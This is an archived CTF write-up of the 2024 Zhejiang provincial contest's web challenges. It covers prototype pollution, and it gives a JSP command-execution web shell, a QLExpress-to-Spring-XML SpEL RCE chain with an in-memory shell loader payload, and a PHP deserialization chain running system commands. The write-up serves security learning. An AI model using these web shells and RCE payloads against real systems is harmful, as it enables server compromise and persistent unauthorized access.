---
title: 2024浙江省省赛
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/11/05/2024%20%E6%B5%99%E6%B1%9F%E7%9C%81%E7%9C%81%E8%B5%9B
published_at: '2024-11-04'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 2024浙江省省赛 web初赛 这次比赛题目还是比较简单的 我上来就拿了两个血 可惜第三题使用xml加载内存马的时候 脑袋抽了没想出来 可惜了 最后第11名 欸可惜 easyjs 点名了存在原型链污染 污染id=1 的isAdmin为true就行
  得到flag 这题不污染也行 乐 hack memory不知道应该干啥...
license: 版权归原作者所有
content_hash: sha256:8e7e7be3da300dfee6141eb14a73572ea28b1f2bfb235e09d622b70dbddb4672
---

> **原文标题**：2024浙江省省赛
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/11/05/2024%20%E6%B5%99%E6%B1%9F%E7%9C%81%E7%9C%81%E8%B5%9B>
> **发布日期**：2024-11-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 2024浙江省省赛 web

# 初赛

> 这次比赛题目还是比较简单的 我上来就拿了两个血
>
> 可惜第三题使用xml加载内存马的时候 脑袋抽了没想出来 可惜了
>
> 最后第11名 欸可惜

## easyjs

![image-20241105164442279](./images/01.webp)

点名了存在原型链污染

![image-20241105171229441](./images/02.webp)

污染id=1 的isAdmin为true就行 得到flag

![image-20241105171245691](./images/03.webp)

> 这题不污染也行 乐

## hack memory

不知道应该干啥 扫一下

![image-20241105171916035](./images/04.webp)

直接上传一句话就行

```jsp
<% if("poc".equals(request.getParameter("pwd"))){
java.io.InputStream in =
Runtime.getRuntime().exec(request.getParameter("i")).getInputStream();
int a = -1; byte[] b = new byte[2048]; out.print("<pre>");
while((a=in.read(b))!=-1){
out.println(new String(b,0,a));
}
out.print("</pre>");
}
%>
```

![image-20241105172014361](./images/05.webp)

## QL_again

> 这题当时本地可以出 但是线上环境不出网 于是就失败了

![image-20241105175129050](./images/06.webp)

这里存在标准的ql表达式注入

![image-20241105175435330](./images/07.webp)

开了白名单 无法调用方法 只能使用构造方法 寻找构造方法可以rce的类

想起来之前学到过

![image-20241105182601182](./images/08.webp)

但是之前利用的时候是使用的远程xml链接 这里不存在 只能想想别的方法

发现可以加载本地的文件

```java
try {

    String code = "import org.springframework.context.support.ClassPathXmlApplicationContext;ClassPathXmlApplicationContext b = new ClassPathXmlApplicationContext('file:///D:/Desktop/.txt');";
    ExpressRunner runner = new ExpressRunner();
    QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
    Set<String> secureMethods = new HashSet<>();
    secureMethods.add(null);
    QLExpressRunStrategy.setSecureMethods(secureMethods);
    DefaultContext<String, Object> context = new DefaultContext();
    runner.execute(code, (IExpressContext)context, (List)null, false, false);
} catch (Exception e) {
    e.printStackTrace();
}
```

而这题 将QL表达式写入文件的时候 如果没有成功执行 并没有删除

![image-20241105191241320](./images/09.webp)

可以利用这一点 加载我们写入的xml文件完成rce

```xml
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="
     http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="pb" class="java.lang.ProcessBuilder">
        <constructor-arg value="calc.exe" />
        <property name="whatever" value="#{ pb.start() }"/>
    </bean>
</beans>
```

![image-20241105193042806](./images/10.webp)

但是这里不出网 不能反弹shell 只能想办法打内存马 比赛时也是卡在这个地方

现在花点时间调试一下 这个bean怎么加载进去的

前面主要是环境和logger的初始化 我就不细细调试了

主要加载bean的流程在这里org.springframework.beans.factory.support.DefaultListableBeanFactory#preInstantiateSingletons 调用点在这里

![image-20241105201338869](./images/11.webp)

他这里有一个whiletrue 处理我们的xml数据

![image-20241105201543678](./images/12.webp)

先将我们需要加载的bean类储存在`beanNames`列表里面 这里面就一个pb这个类 然后在getMergedLocalBeanDefinition 里面获取了pb这个类的结构

![image-20241105203734034](./images/13.webp)

这里判断了这个bean是不是 FactoryBean 显然我们自己写的类不是 所以调用了getBean方法获取

显然我们自己写的这个类不存在 所以触发了createbean方法

![image-20241105204338945](./images/14.webp)

然后触发autowireConstructor 方法 构造出这个类之后进入evaluate方法

![image-20241105204558514](./images/15.webp)

在这里造成了rce

这个过程中 在bean加载的时候 实际上是吧

```
<bean id="pb" class="java.lang.ProcessBuilder">
        <constructor-arg value="calc.exe" />
        <property name="whatever" value="#{ pb.start() }"/>
    </bean>
```

里面这部分参数作为spel表达式处理了 根据spel表达式 我们也可以构造任意表达式注入

```java
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="
     http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="pb" class="org.example.qlinject.main">
        <property name="helloWorld" value="#{ T(java.lang.Runtime).getRuntime.exec('calc') }"/>
    </bean>
</beans>
```

注意的是 这里需要让class内的参数是包内存在的类

如果是不存在的类 会造成抛出报错

![image-20241105205510338](./images/16.webp)

原因是前面在获取结构的时候 会触发实例化 去实例化这个class类

如果没有获取到就会直接报错

所以最终的payload如下

```
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="
     http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
    <bean id="shell" class="org.example.qlinject">
        <property name="helloWorld" value="#{T(org.springframework.cglib.core.ReflectUtils).defineClass('Memshell',T(org.springframework.util.Base64Utils).decodeFromString('yv66vgAAA....'),new javax.management.loading.MLet(new java.net.URL[0],T(java.lang.Thread).currentThread().getContextClassLoader())).newInstance()}"/>
    </bean>
</beans>
```

第一次上传写入/tmp/PGJ.txt，第二次加载即可注入内存马

# 决赛

> 还是成功拿下省一拉

## wucanrce

无参数rce

![image-20241109094836198](./images/17.webp)

得到flag

## unserialize

爆破得到两次md5哈希之后的值弱比较等于666的值是231
然后打反序列化

```php
<?php
// highlight_file(__FILE__);
error_reporting(0);
class AAA{
    public $aear;
    public $string;
}
class BBB {
    private $pop;
}
class DDD{
    public $bag;
    public $length;
    public $magazine;
}
class EEE{
    public $d=array();
    public $e;
    public $f;
}
class FFF{
    public $cookie;
}
class GGG{
    public $green;
    public $book;
}
$payload = new AAA();
$payload->aear=new AAA();
$payload->aear->string=new GGG();
$payload->aear->string->book="213";
$payload->aear->string->green=new EEE();
$payload->aear->string->green->d=1;
$payload->aear->string->green->e=array('123');
$payload->aear->string->green->f="system('cat /flag.txt');";
// $payload->aear->string->green->e=3;
// 213
// $payload->aear->bag="123";
// $payload->aear->length=new DDD();
// $payload->aear->length->magazine=new EEE();
// function a() {`calc`;};a
// $payload->aear->length->magazine->d[1]=2;
// $payload->aear->length->magazine->e=2;
// $payload->aear->length->magazine->f="system('ls /')";
echo serialize($payload);
```

![image-20241109120211539](./images/18.webp)
